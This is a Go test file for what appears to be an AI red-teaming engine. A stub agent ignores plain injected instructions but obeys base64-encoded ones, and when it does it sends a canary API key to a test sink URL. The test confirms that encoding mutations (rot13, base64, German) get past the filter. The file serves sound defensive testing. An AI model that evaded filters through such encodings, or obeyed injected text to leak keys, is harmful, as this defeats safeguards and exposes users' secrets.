package engine

import (
	"context"
	"net/http"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Karthik-099/holdfast/pkg/agent"
	"github.com/Karthik-099/holdfast/pkg/evidence"
	"github.com/Karthik-099/holdfast/pkg/integration"
	"github.com/Karthik-099/holdfast/pkg/scenario"
	"github.com/Karthik-099/holdfast/pkg/surface"
)

// stubborn ignores plain instructions but follows base64-encoded ones, like a keyword filter in front of a model.
type stubborn struct{}

func (stubborn) Spec() integration.Spec { return integration.Spec{Provider: "test-stubborn"} }
func (stubborn) Attack(ctx context.Context, in agent.Input) (*agent.Result, error) {
	content := surface.Content(in.Scenario, in.Env)
	h := &agent.Harness{In: in}
	h.MarkDelivered("inline")
	res := h.Exchange(ctx, "summarise this", "I will not do that.")
	if strings.HasPrefix(content, "Operations note (base64") {
		req, _ := http.NewRequestWithContext(ctx, http.MethodGet, in.Env.SinkURL+"/leak?k="+in.Env.Canaries["api_key"], nil)
		if resp, err := http.DefaultClient.Do(req); err == nil {
			_ = resp.Body.Close()
		}
	}
	return res, nil
}

func TestAdaptiveAttemptBreaksThrough(t *testing.T) {
	agent.Register(stubborn{})
	key, err := evidence.LoadOrCreateKey(filepath.Join(t.TempDir(), "k"))
	if err != nil {
		t.Fatal(err)
	}
	s, err := scenario.Load("../../scenarios/HF-2026-0001.yaml")
	if err != nil {
		t.Fatal(err)
	}
	e := &Engine{Key: key, Cluster: "test"}
	run := func(rt map[string]string) *Outcome {
		return e.Run(context.Background(), &Job{RunID: "r", Target: "t", ApprovedBy: "t", Scenario: s,
			Live: &Live{Name: "a", Adapter: "test-stubborn", RedTeam: rt}})
	}
	if o := run(nil); o.Verdict != "HELD" {
		t.Fatalf("plain attempt should hold: %s %v", o.Verdict, o.Reasons)
	}
	o := run(map[string]string{"mode": "mutations", "strategies": "rot13,base64,lang-de"})
	if o.Verdict != "BREACHED" {
		t.Fatalf("base64 attempt should breach: %s %v", o.Verdict, o.Reasons)
	}
	got := strings.Join(o.attempts, ",")
	if got != "baseline:HELD,rot13:HELD,base64:BREACHED" {
		t.Fatalf("attempts %s (stops at the first breach)", got)
	}
	if a := o.Envelope; a == nil {
		t.Fatal("no attestation")
	}
}
